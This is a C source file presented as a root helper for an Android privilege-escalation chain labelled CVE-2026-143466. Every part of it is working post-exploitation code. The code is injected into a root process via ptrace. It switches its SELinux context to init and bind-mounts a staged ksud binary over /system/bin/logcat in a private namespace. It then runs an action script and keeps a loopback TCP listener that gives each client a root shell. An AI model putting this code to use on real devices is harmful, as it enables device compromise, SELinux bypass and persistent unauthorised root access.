/*
 * CVE-2026-143466 root helper.
 *
 * Injected by the engine into a root process via ptrace.  It writes the
 * ROOTED_FLAG marker with listen=ok, then a child switches to the init
 * domain, binds the staged ksud over /system/bin/logcat in a private mount
 * namespace and runs the supervisor's action script.  The parent stays
 * alive as the root shell listener, as in the reference chain.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>

#define MARKER_PATH "/data/local/tmp/ROOTED_FLAG"
#define ACTION_PATH "/data/local/tmp/uar466/umh_action.sh"
#define LOADER_LOG  "/data/local/tmp/uar466/loader.log"
#define KSUD_PATH   "/data/local/tmp/ksud-s25u-kdp"
#define LOGCAT_PATH "/system/bin/logcat"

static void append_marker(const char *fmt, ...)
{
    char buf[256];
    va_list ap;
    int n;
    int fd;

    va_start(ap, fmt);
    n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n <= 0)
        return;
    if ((size_t)n >= sizeof(buf))
        n = (int)sizeof(buf) - 1;
    fd = open(MARKER_PATH, O_WRONLY | O_APPEND | O_CLOEXEC);
    if (fd >= 0) {
        (void)write(fd, buf, (size_t)n);
        close(fd);
        (void)chmod(MARKER_PATH, 0666);
    }
}

static void write_marker(void)
{
    char buf[128];
    int n = snprintf(buf, sizeof(buf), "uid=%d euid=%d\n", getuid(), geteuid());
    int fd;

    unlink(MARKER_PATH);
    fd = open(MARKER_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
    if (fd >= 0 && n > 0) {
        (void)write(fd, buf, (size_t)n);
        close(fd);
        (void)chmod(MARKER_PATH, 0666);
    }
}

static void run_loader(void)
{
    char *const argv[] = { "/system/bin/sh", ACTION_PATH, NULL };
    char *const envp[] = {
        "PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
        "HOME=/",
        "TMPDIR=/data/local/tmp",
        "ANDROID_DATA=/data",
        "ANDROID_ROOT=/system",
        NULL,
    };
    int log_fd;
    int ctx_fd;
    int ctx_rc = -1;
    int unshare_rc;
    int private_rc = -1;
    int bind_rc = -1;
    int bind_errno = 0;

    log_fd = open(LOADER_LOG, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
    ctx_fd = open("/proc/self/attr/current", O_WRONLY | O_CLOEXEC);
    if (ctx_fd >= 0) {
        ctx_rc = (int)write(ctx_fd, "u:r:init:s0", 11);
        close(ctx_fd);
    }
    errno = 0;
    unshare_rc = unshare(CLONE_NEWNS);
    if (unshare_rc == 0)
        private_rc = mount(NULL, "/", NULL, MS_REC | MS_PRIVATE, NULL);
    if (private_rc == 0) {
        bind_rc = mount(KSUD_PATH, LOGCAT_PATH, NULL, MS_BIND, NULL);
        bind_errno = errno;
    } else {
        bind_errno = errno;
    }
    if (log_fd >= 0) {
        dprintf(log_fd,
                "uid=%d euid=%d context_rc=%d unshare_rc=%d private_rc=%d "
                "bind_rc=%d errno=%d\n",
                getuid(), geteuid(), ctx_rc, unshare_rc, private_rc,
                bind_rc, bind_errno);
        close(log_fd);
    }
    if (bind_rc == 0)
        execve("/system/bin/sh", argv, envp);
    _exit(127);
}

int main(int argc, char **argv)
{
    struct sockaddr_in addr;
    socklen_t addr_len;
    int listener;
    int one = 1;
    int port = 0;

    (void)argc;
    (void)argv;

    write_marker();
    listener = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (listener >= 0)
        (void)setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    addr.sin_port = 0;
    if (listener >= 0 &&
        bind(listener, (struct sockaddr *)&addr, sizeof(addr)) == 0 &&
        listen(listener, 8) == 0) {
        addr_len = sizeof(addr);
        if (getsockname(listener, (struct sockaddr *)&addr, &addr_len) == 0)
            port = (int)ntohs(addr.sin_port);
        append_marker("listen=ok pid=%d port=%d\n", (int)getpid(), port);
        {
            pid_t loader = fork();
            if (loader == 0)
                run_loader();
            if (loader < 0)
                append_marker("loader=fork_failed pid=%d errno=%d\n",
                              (int)getpid(), errno);
        }
        for (;;) {
            int client = accept(listener, NULL, NULL);
            if (client < 0) {
                if (errno == EINTR)
                    continue;
                break;
            }
            {
                pid_t shell = fork();
                if (shell == 0) {
                    dup2(client, 0);
                    dup2(client, 1);
                    dup2(client, 2);
                    close(client);
                    execl("/system/bin/sh", "sh", (char *)NULL);
                    _exit(127);
                }
            }
            close(client);
        }
    } else {
        append_marker("listen=fail pid=%d errno=%d\n", (int)getpid(), errno);
    }
    sleep(3600);
    return 0;
}
